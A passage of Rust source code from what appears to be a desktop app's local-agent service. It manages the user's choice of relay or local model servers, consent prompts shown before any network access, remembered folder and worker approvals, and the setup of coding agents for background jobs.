    /// `grant_path` (its realpath now, if that is still the grant's path), in
    /// model.json: written by Rust only, never sent to or read from the page.
    pub(super) fn remember_worker_folder(&mut self, worker: &str, grant_path: &str) {
        // A yes clicked in a confirm that was up while the agent was removed
        // is never kept: the caller asks only for a start not stopped meanwhile.
        let Some(folder) = yes_folder(grant_path).filter(|_| is_worker_id(worker)) else {
            crate::log_to_file(&format!("[local-agent] not remembering a yes for {worker}: {grant_path} isn't that folder now"));
            return;
        };
        if self.l4.stored.remembers(worker, &folder) {
            return;
        }
        let mut stored = self.l4.stored.clone();
        stored
            .worker_folders
            .push(serde_json::json!({ "worker": worker, "folder": folder }));
        if let Err(e) = self.save_l4(stored) {
            crate::log_to_file(&format!("[local-agent] the yes for {worker} in {folder} isn't remembered: {e}"));
        }
    }

    /// The app log says what was found, when it changes.
    fn log_servers(&self, servers: Option<&[Detected]>) {
        let offered = |s: Option<&[Detected]>| -> Vec<String> {
            s.unwrap_or_default()
                .iter()
                .filter(|d| d.offers())
                .map(|d| format!("{} ({} models)", d.server.name(), d.models.len()))
                .collect()
        };
        let now = offered(servers);
        if offered(self.l4.found.servers.as_deref()) != now {
            crate::log_to_file(&format!(
                "[local-agent] model servers on this Mac: {}",
                if now.is_empty() { "none".into() } else { now.join(", ") }
            ));
        }
    }

    fn save_l4(&mut self, stored: Stored) -> Result<(), String> {
        if self.enabled {
            stored
                .save(&self.paths.root.join(STORE_FILE))
                .map_err(|e| format!("couldn't save the choice: {e}"))?;
        }
        self.l4.stored = stored;
        self.l4.refresh_view();
        Ok(())
    }

    /// Only a model a server on this Mac listed when Rust last looked, and
    /// only on a bundle that runs local models. A switch from the relay to a
    /// local model stops (or parks, when idle) every job still on the relay
    /// or a worker: from then on, nothing of this Mac's may leave it that way.
    /// A background job keeps running ([`leaves_on_local_model`]).
    fn set_model(&mut self, choice: ModelChoice) -> Result<(), String> {
        if !self.enabled {
            return Err("unavailable in this build".into());
        }
        if let ModelChoice::Added { .. } = &choice {
            // Only with a server and the person's yes: [`Actor::change_model`].
            return Err("a server added by address is chosen in Settings, with a yes on this computer".into());
        }
        if let ModelChoice::Local { server, model } = &choice {
            check_model_id(model)?;
            if !self.l4.found.caps.local_model {
                return Err(NO_LOCAL_SUPPORT.into());
            }
            let listed = self
                .l4
                .found
                .servers
                .iter()
                .flatten()
                .any(|d| d.server == *server && d.serves(model));
            if !listed {
                return Err(format!("{} on this Mac doesn't list {model}", server.name()));
            }
        }
        let was = self.l4.choice();
        let stored = Stored {
            model: choice.to_stored(),
            ..self.l4.stored.clone()
        };
        if stored == self.l4.stored {
            return Ok(());
        }
        self.save_l4(stored)?;
        crate::log_to_file(&format!(
            "[local-agent] this Mac's local agents now use {}, from their next launch",
            choice.label()
        ));
        if !choice.is_relay() && was.map_or(true, |w| w.is_relay()) {
            self.stop_jobs_where("this Mac switched to a local model", leaves_on_local_model);
        }
        Ok(())
    }

    /// Park the idle jobs that match and stop the others (cancelled,
    /// resumable). Starts still being prepared are left alone: their launch
    /// re-checks the choice and the yes ([`Actor::run_spec`]) and refuses
    /// only what changed.
    fn stop_jobs_where(&mut self, why: &str, pred: impl Fn(&Job) -> bool) {
        let now = tokio::time::Instant::now();
        let mut park = Vec::new();
        let mut stop = Vec::new();
        for (id, live) in &self.live {
            if live.stop.is_some() || !self.state.job(id).is_some_and(&pred) {
                continue;
            }
            if self.idle_since(id, live, now).is_some() {
                park.push(id.clone());
            } else {
                stop.push(id.clone());
            }
        }
        if !park.is_empty() || !stop.is_empty() {
            crate::log_to_file(&format!(
                "[local-agent] {why}: parking {} job(s), stopping {}",
                park.len(),
                stop.len()
            ));
        }
        for id in park {
            self.park(&id, why);
        }
        for id in stop {
            let _ = self.stop(&id);
        }
    }

    /// The run the handler checked for `job_id`, re-checked against this
    /// moment's choice and yes (they may have changed since).
    pub(super) fn run_spec(&mut self, job_id: &str) -> Result<RunSpec, String> {
        let run = self.l4.checked.remove(job_id).ok_or(CHANGED)?;
        // A background job's coding agent doesn't run on this computer's model: a change of it is none of its.
        let own_model = run.worker.as_ref().is_some_and(|w| w.restricted);
        if !own_model && self.l4.choice()? != run.model {
            return Err(CHANGED.into());
        }
        let recorded = self.state.job(job_id).and_then(|j| j.worker.clone());
        if recorded.as_deref() != run.worker.as_ref().map(|w| w.worker.id.as_str()) {
            return Err(CHANGED.into());
        }
        // Its model and effort (721): the ones the job record keeps.
        let job = self.state.job(job_id);
        let kept = (job.and_then(|j| j.worker_model.as_deref()), job.and_then(|j| j.worker_effort.as_deref()));
        let run_choice = run.worker.as_ref().map_or((None, None), |w| (w.model.as_deref(), w.effort.as_deref()));
        if kept != run_choice {
            return Err(CHANGED.into());
        }
        if let Some(w) = &run.worker {
            if !w.restricted && !run.model.is_relay() {
                return Err(CHANGED.into());
            }
        }
        // A background job runs restricted, and only on its yes (phase 5).
        let background = job.is_some_and(|j| j.background);
        if background != run.worker.as_ref().is_some_and(|w| w.restricted) {
            return Err(CHANGED.into());
        }
        if let Some(w) = run.worker.as_ref().filter(|w| w.restricted) {
            if !self.l4.stored.background(&w.worker.id) {
                return Err(not_allowed(&format!("background jobs on {} were switched off", w.worker.label)));
            }
        }
        Ok(run)
    }
}

impl LocalAgentService {
    #[cfg(test)]
    pub(super) async fn models(&self) -> Result<L4View, String> {
        self.ask(|reply| super::Cmd::Workers(Cmd::View { reply })).await
    }

    /// `local_agent_status`'s `localModel`: this Mac's choice is a local model
    /// and the bundle at `agent_dir` runs it, so jobs think on this Mac. Only
    /// that: the page never learns which model or server.
    pub(super) async fn uses_local_model(&self, agent_dir: Option<&Path>) -> bool {
        let Ok(Ok(choice)) = self.ask(|reply| super::Cmd::Workers(Cmd::Choice { reply })).await else {
            return false;
        };
        !choice.is_relay() && agent_dir.is_some_and(|d| bundle_caps(d).local_model)
    }

    /// `local_models_call` (models-and-jobs phase 4): answer a server job's
    /// model call with the model picked here, and nowhere else
    /// ([`super::model_calls`]).
    pub(crate) async fn call_local_model(&self, request: &serde_json::Value) -> Result<serde_json::Value, String> {
        let held = self.ask(|reply| super::Cmd::Workers(Cmd::Local { reply })).await?;
        let ctx = super::model_calls::Ctx {
            choice: held.choice,
            allowed_servers: held.allowed_servers,
            added: held.added,
        };
        let out = super::model_calls::call(ctx, request).await;
        // A call may have opened a model server: the next list looks again.
        self.forget_servers_look();
        out
    }

    /// The next `local_models_list` looks at the servers again.
    fn forget_servers_look(&self) {
        if let Ok(mut l) = self.servers_looked.lock() {
            *l = None;
        }
    }

    /// A model server's yes for jobs, taken back (the tray, or Settings
    /// through `local_models_request_change`). Never asks.
    pub(crate) async fn allow_server(&self, id: String, allowed: bool) -> Result<(), String> {
        self.change_local_model(Change::AllowServer { id, allowed }).await
    }

    /// The tray's Model menu (native only: no command calls it).
    pub(crate) async fn set_model(&self, choice: ModelChoice) -> Result<(), String> {
        let out = self.ask(|reply| super::Cmd::Workers(Cmd::Set { choice, reply })).await?;
        self.forget_servers_look();
        out
    }

    /// `local_agent_status`'s `workers`: what a start may name right now.
    /// `local_models_list`: the servers this computer's agents may use and
    /// their models, and which one is chosen. Read-only; names only (the
    /// server keeps a model's name as a label). The added servers are asked
    /// now, each on its checked address; the fixed-port ones are as the
    /// looked at now (the watcher only looks while a folder is shared). Ollama and LM
    /// Studio installed but not running are listed too, with the models they
    /// keep on disk ([`super::installed`]; Ollama only), and each server says
    /// whether the person said yes to its models for jobs.
    ///
    /// The relay's heartbeat asks once a minute: the last look is reused for
    /// [`LOOK_AGAIN_AFTER`] unless `fresh` (an explicit ask), and it is
    /// forgotten after any change of the model or of a server's yes, and
    /// after a model call. A list never makes the tray's Model menu appear.
    pub(crate) async fn local_models_list(&self, fresh: bool) -> Result<LocalModelsList, String> {
        let mut held = self.ask(|reply| super::Cmd::Workers(Cmd::Local { reply })).await?;
        let enabled = super::LOCAL_AGENT_RUNS_HERE;
        let reused = if fresh {
            None
        } else {
            self.servers_looked
                .lock()
                .ok()
                .and_then(|l| l.clone())
                .filter(|l| l.at.elapsed() < LOOK_AGAIN_AFTER)
        };
        let looked = match reused {
            Some(l) => l,
            None => {
                // Looked at now: the watcher looks only while a folder is shared.
                let mut l = ServersLooked {
                    at: std::time::Instant::now(),
                    servers: held.servers.clone(),
                    installed: super::installed::scan_here().await,
                    local_model: held.local_model,
                };
                if enabled {
                    let found = detect_all().await;
                    let _ = self.cmds.send(super::Cmd::Workers(Cmd::ServersSeen(found.clone())));
                    l.servers = Some(found);
                    if !l.local_model {
                        l.local_model = self.resolver.resolve(false).await.agent_dir.as_deref().is_some_and(|d| bundle_caps(d).local_model);
                    }
                    if let Ok(mut cache) = self.servers_looked.lock() {
                        *cache = Some(l.clone());
                    }
                }
                l
            }
        };
        held.servers = looked.servers;
        held.local_model = held.local_model || looked.local_model;
        let installed = looked.installed;
        let windows = super::model_calls::known_windows();
        let ctx = super::model_calls::Ctx {
            choice: held.choice.clone(),
            allowed_servers: held.allowed_servers.clone(),
            added: held.added.clone(),
        };
        let windows_of = |id: &str| -> std::collections::BTreeMap<String, u32> {
            windows.iter().filter(|(s, _, _)| s == id).map(|(_, m, t)| (m.clone(), *t)).collect()
        };
        let mut servers: Vec<LocalModelServer> = Vec::new();
        for d in held.servers.iter().flatten() {
            let id = d.server.as_str();
            let on_disk = installed.iter().find(|i| i.server == d.server);
            let mut refused = d.refused.map(str::to_string);
            // Only a build outside the app is there (Homebrew's): it is never started, and when it runs its port is refused.
            if !d.running && refused.is_none() && on_disk.is_some_and(|i| i.command_only) {
                refused = Some(NOT_SIGNED.into());
            }
            if !d.running && refused.is_none() && on_disk.is_none() {
                // Neither running nor installed: nothing to say about it.
                continue;
            }
            // Only Ollama is opened for a job and has its models on disk offered (LM Studio unproven).
            let startable = !d.running && refused.is_none() && super::installed::can_start(d.server) && on_disk.is_some_and(|i| i.app.is_some());
            servers.push(LocalModelServer {
                id: id.into(),
                name: d.server.name().into(),
                url: d.server.base_url().trim_end_matches("/v1").into(),
                kind: id.into(),
                running: d.running,
                models: d.models.iter().take(LIST_MODELS).cloned().collect(),
                added_by_you: false,
                on_this_computer: true,
                refused,
                installed: on_disk.is_some(),
                disk_models: if startable { on_disk.map(|i| i.models.iter().take(LIST_MODELS).cloned().collect()).unwrap_or_default() } else { Vec::new() },
                allowed: ctx.allowed(id),
                context_windows: windows_of(id),
            });
        }
        // Each added server asked at once, each on its own checked address.
        let mut asks = tokio::task::JoinSet::new();
        for (i, a) in held.added.iter().cloned().enumerate() {
            asks.spawn(async move {
                let mut here = false;
                let found = async {
                    let resolved = resolve_added(&a.url).await?;
                    here = resolved.on_this_computer;
                    super::servers::probe(&resolved).await
                }
                .await;
                let line = LocalModelServer {
                    id: a.url.clone(),
                    name: a.kind.name().into(),
                    url: a.url.clone(),
                    kind: a.kind.as_str().into(),
                    running: found.is_ok(),
                    models: found
                        .as_ref()
                        .map(|f| f.models.iter().take(LIST_MODELS).cloned().collect())
                        .unwrap_or_default(),
                    added_by_you: true,
                    on_this_computer: here,
                    refused: found.err(),
                    installed: false,
                    disk_models: Vec::new(),
                    allowed: false,
                    context_windows: Default::default(),
                };
                (i, line)
            });
        }
        let mut added: Vec<(usize, LocalModelServer)> = Vec::new();
        while let Some(done) = asks.join_next().await {
            if let Ok(line) = done {
                added.push(line);
            }
        }
        added.sort_by_key(|(i, _)| *i);
        servers.extend(added.into_iter().map(|(_, mut l)| {
            l.allowed = l.on_this_computer && ctx.allowed(&l.id);
            l.context_windows = windows_of(&l.id);
            l
        }));
        let chosen = match held.choice {
            Ok(ModelChoice::Relay) => Some(LocalChosen { server: None, model: None }),
            Ok(ModelChoice::Local { server, model }) => Some(LocalChosen {
                server: Some(server.as_str().into()),
                model: Some(model),
            }),
            Ok(ModelChoice::Added { url, model }) => Some(LocalChosen {
                server: Some(url),
                model: Some(model),
            }),
            Err(_) => None,
        };
        Ok(LocalModelsList {
            can_run_local: held.local_model,
            servers,
            chosen,
        })
    }

    /// After the person's yes in the native confirm: keep the change.
    pub(crate) async fn change_local_model(&self, change: Change) -> Result<(), String> {
        let out = self.ask(|reply| super::Cmd::Workers(Cmd::Change { change, reply })).await?;
        // Right after a yes or a take-back, the list looks again.
        self.forget_servers_look();
        out
    }

    /// `local_models_request_change`: a change Settings › Models asked for.
    /// The confirm comes FIRST: before it, nothing touches the network (an
    /// address is checked for its shape only, a fixed-port server against
    /// what the watcher last found), so a page can't use this to look around
    /// the person's network. One confirm at a time; "Not now" is its default
    /// button and no answer within its wait is a no. After a yes, an added
    /// server is resolved (private addresses only) and asked what it lists;
    /// anything wrong then is [`ADDED_NOT_USABLE`] and nothing is saved.
    pub(crate) async fn local_model_request(&self, server: String, model: Option<String>) -> Result<String, String> {
        use super::prompts::{NativePrompt, LOCAL_MODEL_ADD, LOCAL_MODEL_DENY, LOCAL_MODEL_USE};
        use super::servers::{self, ConfirmFor};
        let model = model.filter(|m| !m.is_empty());
        if let Some(m) = &model {
            check_model_id(m)?;
        }
        // A server's yes for jobs, taken back: never asked, never refused.
        if let Some(id) = server.strip_prefix(JOBS_OFF) {
            if model.is_some() || !(LocalServer::parse(id).is_some() || servers::check_url(id).is_ok_and(|u| u.url == id)) {
                return Err("that isn't a model server".into());
            }
            self.allow_server(id.to_string(), false).await?;
            return Ok(CONFIRMED.into());
        }
        // A server's yes for jobs ("Built: local models found for you, one per job"): one confirm per server.
        if model.is_none() {
            if let Some(answer) = self.ask_jobs_yes(&server).await? {
                return Ok(answer);
            }
        }
        let (pending, title, body) = match server.as_str() {
            "relay" => {
                if model.is_some() {
                    return Err("Native Intelligence's models take no model name".into());
                }
                (
                    Pending::Relay,
                    "Use Native Intelligence's models on this computer?".to_string(),
                    format!(
                        "Your agents on this computer will think with Native Intelligence's models again. {}",
                        servers::ONLY_YOU
                    ),
                )
            }
            "ollama" | "lmstudio" => {
                let fixed = if server == "ollama" { LocalServer::Ollama } else { LocalServer::LmStudio };
                let model = model.ok_or("pick one of its models")?;
                let held = self.ask(|reply| super::Cmd::Workers(Cmd::Local { reply })).await?;
                let listed = held
                    .servers
                    .iter()
                    .flatten()
                    .any(|d| d.server == fixed && d.serves(&model));
                if !listed {
                    return Err(format!("{} on this computer doesn't list {model} right now", fixed.name()));
                }
                let kind = if fixed == LocalServer::Ollama { servers::Flavor::Ollama } else { servers::Flavor::Lmstudio };
                let url = fixed.base_url().trim_end_matches("/v1").to_string();
                let (title, body) = servers::confirm_text(ConfirmFor::Found { kind, url: &url }, Some(&model));
                (Pending::Local { server: fixed, model }, title, body)
            }
            raw => {
                let checked = servers::check_url(raw)?;
                let (title, body) = servers::confirm_text(ConfirmFor::Added { url: &checked.url }, model.as_deref());
                (Pending::Add { url: checked, model }, title, body)
            }
        };
        let allow = match &pending {
            Pending::Add { model: None, .. } => LOCAL_MODEL_ADD,
            _ => LOCAL_MODEL_USE,
        };
        let prompt = NativePrompt {
            title,
            body,
            allow: allow.into(),
            deny: LOCAL_MODEL_DENY.into(),
            warning: !matches!(pending, Pending::Relay),
        };
        let (answer, wait) = self
            .ask(|reply| super::Cmd::Workers(Cmd::AskLocalModel { prompt, reply }))
            .await??;
        let up = LocalModelAsk(self.cmds.clone());
        let yes = matches!(tokio::time::timeout(wait, answer).await, Ok(Ok(true)));
        drop(up);
        if !yes {
            return Ok(DECLINED.into());
        }
        let change = match pending {
            Pending::Relay => Change::Relay,
            Pending::Local { server, model } => Change::Local { server, model },
            Pending::Add { url, model } => {
                let found = async {
                    let resolved = servers::resolve_private(&url).await?;
                    let found = servers::probe(&resolved).await?;
                    if let Some(m) = &model {
                        if !found.models.contains(m) {
                            return Err(format!("{} doesn't list {m}", url.url));
                        }
                    }
                    Ok::<_, String>(found)
                }
                .await;
                let found = found.map_err(|why| {
                    crate::log_to_file(&format!("[local-agent] an added model server wasn't kept: {why}"));
                    ADDED_NOT_USABLE.to_string()
                })?;
                Change::Add {
                    server: servers::AddedServer { url: url.url, kind: found.kind },
                    model,
                }
            }
        };
        self.change_local_model(change).await?;
        Ok(CONFIRMED.into())
    }

    /// `local_models_request_change { server, model: none }` for a server on
    /// this computer: the person's yes to its models for jobs, asked once
    /// ("Not now" the default; no answer is a no). Ollama or LM Studio, or a
    /// server already added whose every address is loopback. `None`: the
    /// request is the older one (an address not added yet: add it).
    async fn ask_jobs_yes(&self, server: &str) -> Result<Option<String>, String> {
        use super::prompts::{NativePrompt, LOCAL_MODEL_ALLOW, LOCAL_MODEL_DENY};
        let held = self.ask(|reply| super::Cmd::Workers(Cmd::Local { reply })).await?;
        let (name, url, kind) = match LocalServer::parse(server) {
            Some(fixed) => (
                fixed.name().to_string(),
                fixed.base_url().trim_end_matches("/v1").to_string(),
                super::servers::JobsServer::Found { opens: super::installed::can_start(fixed) },
            ),
            None => {
                let Some(added) = held.added.iter().find(|a| a.url == server) else {
                    return Ok(None);
                };
                // Checked now, as a call will be: only a server on this computer.
                let resolved = resolve_added(&added.url).await.map_err(|_| ADDED_NOT_USABLE.to_string())?;
                if !resolved.on_this_computer {
                    return Err(super::servers::ON_YOUR_NETWORK.into());
                }
                (format!("{} (added by you)", added.kind.name()), added.url.clone(), super::servers::JobsServer::Added)
            }
        };
        let ctx = super::model_calls::Ctx {
            choice: held.choice,
            allowed_servers: held.allowed_servers,
            added: held.added,
        };
        if ctx.allowed(server) {
            return Ok(Some(CONFIRMED.into()));
        }
        let (title, body) = super::servers::jobs_confirm_text(&name, &url, kind);
        let prompt = NativePrompt {
            title,
            body,
            allow: LOCAL_MODEL_ALLOW.into(),
            deny: LOCAL_MODEL_DENY.into(),
            warning: true,
        };
        let (answer, wait) = self
            .ask(|reply| super::Cmd::Workers(Cmd::AskLocalModel { prompt, reply }))
            .await??;
        let up = LocalModelAsk(self.cmds.clone());
        let yes = matches!(tokio::time::timeout(wait, answer).await, Ok(Ok(true)));
        drop(up);
        if !yes {
            return Ok(Some(DECLINED.into()));
        }
        self.allow_server(server.to_string(), true).await?;
        Ok(Some(CONFIRMED.into()))
    }

    pub(super) async fn offered_workers(&self) -> Vec<WorkerOffer> {
        self.ask(|reply| super::Cmd::Workers(Cmd::Offered { reply }))
            .await
            .unwrap_or_default()
    }

    /// `local_agent_status`'s `backgroundAgents` (phase 5).
    pub(super) async fn background_agents(&self) -> Vec<String> {
        self.ask(|reply| super::Cmd::Workers(Cmd::BackgroundAgents { reply }))
            .await
            .unwrap_or_default()
    }

    /// `local_agent_background_request` (phase 5; one-click since
    /// 2026-12-09, [`super::setup`]): `allow`, set the agent up for
    /// background jobs on this computer: installed (no process), the
    /// person's yes in a native confirm, then signed in and one test message
    /// it must answer (its first processes); only then is the yes kept. A yes already there answers at once. Not
    /// `allow`: the agent removed, every yes for it taken back, with no
    /// confirm. `"confirmed"` or `"declined"` (a no, or no answer); `Err`
    /// with a sentence for anything else.
    pub(crate) async fn background_request(&self, worker: String, allow: bool) -> Result<String, String> {
        check_worker_id(&worker)?;
        if !allow {
            self.ask(|reply| super::Cmd::Workers(Cmd::BackgroundOff { worker, reply })).await??;
            return Ok(CONFIRMED.into());
        }
        let launch = self.launch_config().await?;
        self.background_setup(worker, launch).await
    }

    /// [`LocalAgentService::background_request`]'s setup, on `launch`. No
    /// process of the agent starts before the person's yes.
    pub(super) async fn background_setup(&self, worker: String, launch: LaunchConfig) -> Result<String, String> {
        check_worker_id(&worker)?;
        let Some(begun) = self
            .ask(|reply| super::Cmd::Workers(Cmd::SetupBegin { worker: worker.clone(), reply }))
            .await??
        else {
            return Ok(CONFIRMED.into());
        };
        // Whatever becomes of it (an error, a no, the caller gone), it ends.
        let mut end = SetupEnd {
            cmds: self.cmds.clone(),
            token: begun.token,
            worker: worker.clone(),
            declined: false,
        };
        let token = begun.token;
        let label = begun.label.clone();
        // 1. Installed: its CLI on the login shell's PATH, looked for now (no process).
        let run = login_run_for(&launch, &worker).map_err(|_| not_installed(&label, &worker, &launch))?;
        // 2. The person's yes, in the native confirm, before anything runs.
        let (answer, wait) = self
            .ask(|reply| super::Cmd::Workers(Cmd::AskBackground { token, label: label.clone(), reply }))
            .await??;
        // No answer within its wait is a no; the alert closes itself.
        if !matches!(tokio::time::timeout(wait, answer).await, Ok(Ok(true))) {
            crate::log_to_file(&format!("[local-agent] background jobs on {worker}: the person didn't say yes"));
            end.declined = true;
            return Ok(DECLINED.into());
        }
        // 3. Signed in.
        self.probe(&begun, &run, &launch, super::setup::Probe::SignIn)
            .await
            .map_err(|e| e.sentence(|why| signed_in_unknown(&label, why)))?;
        // 4. One test message it must answer.
        self.probe(&begun, &run, &launch, super::setup::Probe::Turn)
            .await
            .map_err(|e| {
                e.sentence(|why| format!("{label}'s test message failed, so it isn't set up for background jobs: {why}"))
            })?;
        let since = begun.since;
        let kept = self
            .ask(|reply| super::Cmd::Workers(Cmd::BackgroundAnswer { token, worker, since, reply }))
            .await??;
        Ok(if kept { CONFIRMED } else { DECLINED }.into())
    }

    /// One setup check: the stand-in's answer in tests, else the adapter in
    /// check mode, prepared, watched and cleaned up by the actor.
    async fn probe(
        &self,
        begun: &SetupBegun,
        run: &WorkerRun,
        launch: &LaunchConfig,
        probe: super::setup::Probe,
    ) -> Result<(), ProbeFailed> {
        if let Some(answer) = begun.fake.as_ref().and_then(|fake| fake(probe, &run.worker.id)) {
            return answer.map_err(ProbeFailed::Said);
        }
        let made = self
            .ask(|reply| {
                super::Cmd::Workers(Cmd::ProbePrepare {
                    token: begun.token,
                    worker: run.worker.clone(),
                    bin: run.bin.clone(),
                    probe,
                    launch: launch.clone(),
                    reply,
                })
            })
            .await
            .and_then(|r| r)
            .map_err(ProbeFailed::Stopped)?;
        let cmds = self.cmds.clone();
        let job_id = made.job_id.clone();
        let out = super::setup::run(&made, probe.within(), move |pid| {
            let _ = cmds.send(super::Cmd::Workers(Cmd::ProbeStarted { job_id, pid }));
        })
        .await;
        let (tx, rx) = oneshot::channel();
        let _ = self.cmds.send(super::Cmd::Workers(Cmd::ProbeDone {
            job_id: made.job_id.clone(),
            logins: made.logins.clone(),
            reply: tx,
        }));
        if let Ok(Some(why)) = rx.await {
            return Err(ProbeFailed::Stopped(why));
        }
        out.map_err(ProbeFailed::Said)
    }

    async fn precheck(&self, job_id: Option<String>) -> Result<Precheck, String> {
        self.ask(|reply| super::Cmd::Workers(Cmd::Precheck { job_id, reply })).await
    }

    /// Before a start: the model and worker it would run on, checked here,
    /// before a slot is taken, an idle job parked or a worktree made. `None`:
    /// the job already runs (the start is a no-op; nothing is looked at).
    /// The worker named, or the one the job keeps, is looked up in the
    /// bundle's registry on disk: an id it doesn't list is refused.
    pub(super) async fn check_start(&self, args: &Checked, launch: &LaunchConfig) -> Result<Option<RunSpec>, String> {
        let pre = self.precheck(args.job_id.clone()).await?;
        // The job's worker: the one it keeps, else the one this start names.
        let worker = pre.recorded.clone().or_else(|| args.worker.clone());
        let bundle = BundleWorkers::read(launch, worker.is_some());
        // Even for a job that runs (the start is then a no-op): a start may
        // not name another worker.
        if pre.exists {
            check_same_worker(pre.recorded.as_deref(), args.worker.as_deref(), |r| bundle.label(r))?;
        }
        // Its model and effort (721): the ones it keeps; a start may not name others.
        let choice = if pre.exists {
            check_same_choice(&pre.recorded_choice, (args.model.as_deref(), args.effort.as_deref()))?;
            pre.recorded_choice.clone()
        } else {
            (args.model.clone(), args.effort.clone())
        };
        // A background job stays one, and nothing else becomes one (phase 5).
        if pre.exists && pre.recorded_background != args.background {
            return Err(if pre.recorded_background {
                "this job is a background job; it starts only as one".into()
            } else {
                "this job isn't a background job".into()
            });
        }
        let background = args.background || pre.recorded_background;
        if background {
            check_background(&pre, worker.as_deref(), &bundle)?;
        }
        if pre.live {
            return Ok(None);
        }
        if worker.is_some() {
            let asked = args.resume.as_ref().map(|r| r.eve_session_id.as_str());
            check_worker_resume(asked, pre.session.as_deref())?;
        }
        self.plan_run(pre, worker.as_deref(), choice, bundle, args.local_model, launch, background)
            .await
            .map(Some)
    }

    /// Hand the checked run to the actor for `job_id`'s launch.
    pub(super) fn stash_run(&self, job_id: &str, run: Option<RunSpec>) {
        if let Some(run) = run {
            let _ = self.cmds.send(super::Cmd::Workers(Cmd::Checked {
                job_id: job_id.to_string(),
                run,
            }));
        }
    }

    /// Before a resume: the same checks, on the job's own worker, which it
    /// answers (from the registry) for the resume's confirm.
    pub(super) async fn check_resume(
        &self,
        job_id: &str,
        local_model: Option<bool>,
        launch: &LaunchConfig,
    ) -> Result<Option<Worker>, String> {
        let pre = self.precheck(Some(job_id.to_string())).await?;
        if pre.live {
            // The resume itself says it's already running.
            return Ok(None);
        }
        let worker = pre.recorded.clone();
        let choice = pre.recorded_choice.clone();
        let bundle = BundleWorkers::read(launch, worker.is_some());
        // A background job resumes as one, on its yes only (phase 5).
        let background = pre.recorded_background;
        if background {
            check_background(&pre, worker.as_deref(), &bundle)?;
        }
        if worker.is_some() {
            check_worker_resume(None, pre.session.as_deref())?;
        }
        let run = self
            .plan_run(pre, worker.as_deref(), choice, bundle, local_model, launch, background)
            .await?;
        let worker = run.worker.as_ref().map(|w| w.worker.clone());
        self.stash_run(job_id, Some(run));
        Ok(worker)
    }

    #[allow(clippy::too_many_arguments)]
    async fn plan_run(
        &self,
        pre: Precheck,
        worker: Option<&str>,
        choice: (Option<String>, Option<String>),
        bundle: BundleWorkers,
        local_model: Option<bool>,
        launch: &LaunchConfig,
        background: bool,
    ) -> Result<RunSpec, String> {
        // A background job's refusals for want of its worker carry the prefix (phase 5).
        let refuse = |e: String| if background { not_allowed(&e) } else { e };
        let model = pre.choice?;
        // The recorded mode narrows our own agent's tools; a coding agent never thinks on this
        // computer's model, and the server reads no mode for one.
        if worker.is_none() {
            check_mode(local_model, &model)?;
        }
        let Some(id) = worker else {
            // Only a coding agent is started on a chosen model (721); never ours.
            if choice.0.is_some() || choice.1.is_some() {
                return Err(CHOICE_WITHOUT_WORKER.into());
            }
            if let ModelChoice::Local { server, model: id } = &model {
                if !bundle.caps.local_model {
                    return Err(NO_LOCAL_SUPPORT.into());
                }
                let found = (pre.detect)().await;
                let verdict = served(&found, *server, id);
                let _ = self.cmds.send(super::Cmd::Workers(Cmd::Servers(found)));
                if let Err(why) = verdict {
                    crate::log_to_file(&format!("[local-agent] a start was refused: {why}"));
                    return Err(LOCAL_DOWN.into());
                }
            }
            let mut local = None;
            if let ModelChoice::Added { url, model: id } = &model {
                if !bundle.caps.local_model {
                    return Err(NO_LOCAL_SUPPORT.into());
                }
                match added_serves(url, id).await {
                    Ok(found) => local = Some(found),
                    Err(why) => {
                        crate::log_to_file(&format!("[local-agent] a start was refused: {why}"));
                        return Err(LOCAL_DOWN.into());
                    }
                }
            }
            return Ok(RunSpec { model, worker: None, local });
        };
        // Only an agent the bundle on disk lists: never one the page made up.
        let worker = bundle.registry.as_ref().ok_or(NO_WORKERS)?.resolve(id)?.clone();
        // Its model and effort (721): only what this bundle's registry lists for it.
        check_model_choice(&worker, choice.0.as_deref(), choice.1.as_deref())?;
        let name = &worker.label;
        // A local model keeps this computer's folders on it, and a coding agent sends what it
        // reads to its maker. A background job has no folder of this computer's (its scratch
        // folder is empty, and it runs restricted to our tools), so it alone runs.
        if !model.is_relay() && !background {
            return Err(refuse(format!(
                "this Mac uses a local model: the model runs here, and Native Intelligence tools still go through Native Intelligence. To use \
                 {name}, pick Native Intelligence in {WHERE}"
            )));
        }
        let Some(bin) = find_worker_cli(&launch.tool_path, &launch.home, &worker.cli) else {
            return Err(refuse(format!(
                "{name} isn't installed on this Mac: there's no `{}` on your login shell's PATH. Native Intelligence doesn't \
                 install it; install it yourself, then start the job again",
                worker.cli
            )));
        };
        let bin = bin
            .to_str()
            .ok_or_else(|| format!("the path of `{}` is not valid UTF-8", worker.cli))?
            .to_string();
        Ok(RunSpec {
            model,
            local: None,
            worker: Some(WorkerRun {
                worker,
                adapter: bundle.files.adapter,
                bin,
                fence_dir: String::new(),
                closed_ports: Vec::new(),
                tools_file: None,
                model: choice.0,
                effort: choice.1,
                restricted: background,
            }),
        })
    }
}

/// A worker's adapter and CLI for `launch`, without the launch's checks (the
/// yes, the model): for `--return-logins` on a job that isn't running
/// ([`super::fence`]). `fence_dir` is left for the caller.
pub(super) fn login_run_for(launch: &LaunchConfig, id: &str) -> Result<WorkerRun, String> {
    let bundle = BundleWorkers::read(launch, true);
    let worker = bundle.registry.as_ref().ok_or(NO_WORKERS)?.resolve(id)?.clone();
    let bin = find_worker_cli(&launch.tool_path, &launch.home, &worker.cli)
        .ok_or_else(|| format!("there's no `{}` on the login shell's PATH", worker.cli))?
        .to_str()
        .ok_or("the CLI's path is not valid UTF-8")?
        .to_string();
    Ok(WorkerRun {
        worker,
        adapter: bundle.files.adapter,
        bin,
        fence_dir: String::new(),
        closed_ports: Vec::new(),
        tools_file: None,
        model: None,
        effort: None,
        restricted: false,
    })
}

/// `local_agent_background_request`'s answers.
pub const CONFIRMED: &str = "confirmed";
pub const DECLINED: &str = "declined";

/// A setup or its confirm while Local Agents are switched off.
pub const LOCAL_AGENTS_OFF: &str = "Local Agents are switched off in the menu bar: switch them on, then try again";

/// A second setup while one is under way (or a late step of one that ended).
pub const ANOTHER_SETUP: &str = "another coding agent is being set up on this computer: finish that first";

/// A setup asked again too soon after the person's no.
fn setup_backed_off(label: &str, left: Duration) -> String {
    format!(
        "{label} wasn't set up for background jobs a few minutes ago (no yes), so Native Intelligence won't ask \
         about it again for {}",
        super::starts::minutes(left)
    )
}

/// A setup check's run id: `setup-<agent>-<uuid>`, so a check the app left
/// running at a crash names its agent ([`setup_run_worker`]).
fn setup_run_id(worker: &str) -> Result<String, String> {
    let id = format!("setup-{worker}-{}", uuid::Uuid::new_v4().simple());
    if super::is_safe_id(&id) {
        Ok(id)
    } else {
